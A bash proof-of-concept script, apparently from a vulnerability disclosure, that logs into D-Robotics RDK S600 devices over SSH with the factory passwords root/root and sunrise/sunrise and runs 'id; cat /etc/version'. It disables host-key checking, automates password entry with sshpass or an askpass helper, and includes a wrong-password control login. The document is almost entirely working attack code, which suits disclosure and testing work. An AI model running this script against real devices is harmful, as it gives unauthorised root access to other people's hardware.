#!/usr/bin/env bash
#
# RDKS600-F2 - D-Robotics RDK S600 V5.1.1 default credentials on the SSH service
#
# Logs in with the shipped default passwords and runs
# 'id; cat /etc/version' on the device. 

#
# Requirements: bash, openssh-client. Optional: sshpass (used when available);
#               otherwise the script uses SSH_ASKPASS + setsid, or falls back to
#               printing the manual reproduction commands.
#
# Usage:
#   HOST=<device-ip> ./poc.sh
#   HOST=<device-ip> PORT=22 ./poc.sh
#
# Expected results:
#   root    -> uid=0(root) gid=0(root) groups=0(root)
#              <version, e.g. 5.1.1>
#   sunrise -> uid=1000(sunrise) ... groups=...27(sudo)...989(misc)...
#   control (wrong password) -> Permission denied (publickey,password)
#
set -uo pipefail

HOST="${HOST:-<device-ip>}"
PORT="${PORT:-22}"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
          -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1
          -o ConnectTimeout=10 -p "$PORT")

login() {
    local user="$1" pass="$2"
    if command -v sshpass >/dev/null 2>&1; then
        sshpass -p "$pass" ssh "${SSH_OPTS[@]}" "$user@$HOST" 'id; cat /etc/version' 2>&1 \
            | grep -v '^Warning: Permanently added'
    elif command -v setsid >/dev/null 2>&1; then
        cat > "$WORK/askpass" <<'EOS'
#!/bin/sh
echo "$RDK_POC_PW"
EOS
        chmod 700 "$WORK/askpass"
        RDK_POC_PW="$pass" SSH_ASKPASS="$WORK/askpass" SSH_ASKPASS_REQUIRE=force \
            setsid -w ssh "${SSH_OPTS[@]}" "$user@$HOST" 'id; cat /etc/version' 2>&1 \
            | grep -v '^Warning: Permanently added'
    else
        echo "    [manual] ssh ${user}@${HOST} -p ${PORT}   # password: ${pass}"
        return 2
    fi
}

echo "[*] target $HOST:$PORT"
echo
echo "[*] account root / root"
login root root
echo
echo "[*] account sunrise / sunrise"
login sunrise sunrise
echo
echo "[*] control: root with a wrong password"
if command -v sshpass >/dev/null 2>&1; then
    sshpass -p 'wrong-password' ssh "${SSH_OPTS[@]}" "root@$HOST" 'id' 2>&1 | tail -1
else
    echo "    (skipped; sshpass not installed)"
fi
echo
echo "[*] done. A successful root login on a device that still uses the factory"
echo "    configuration demonstrates the vulnerability."
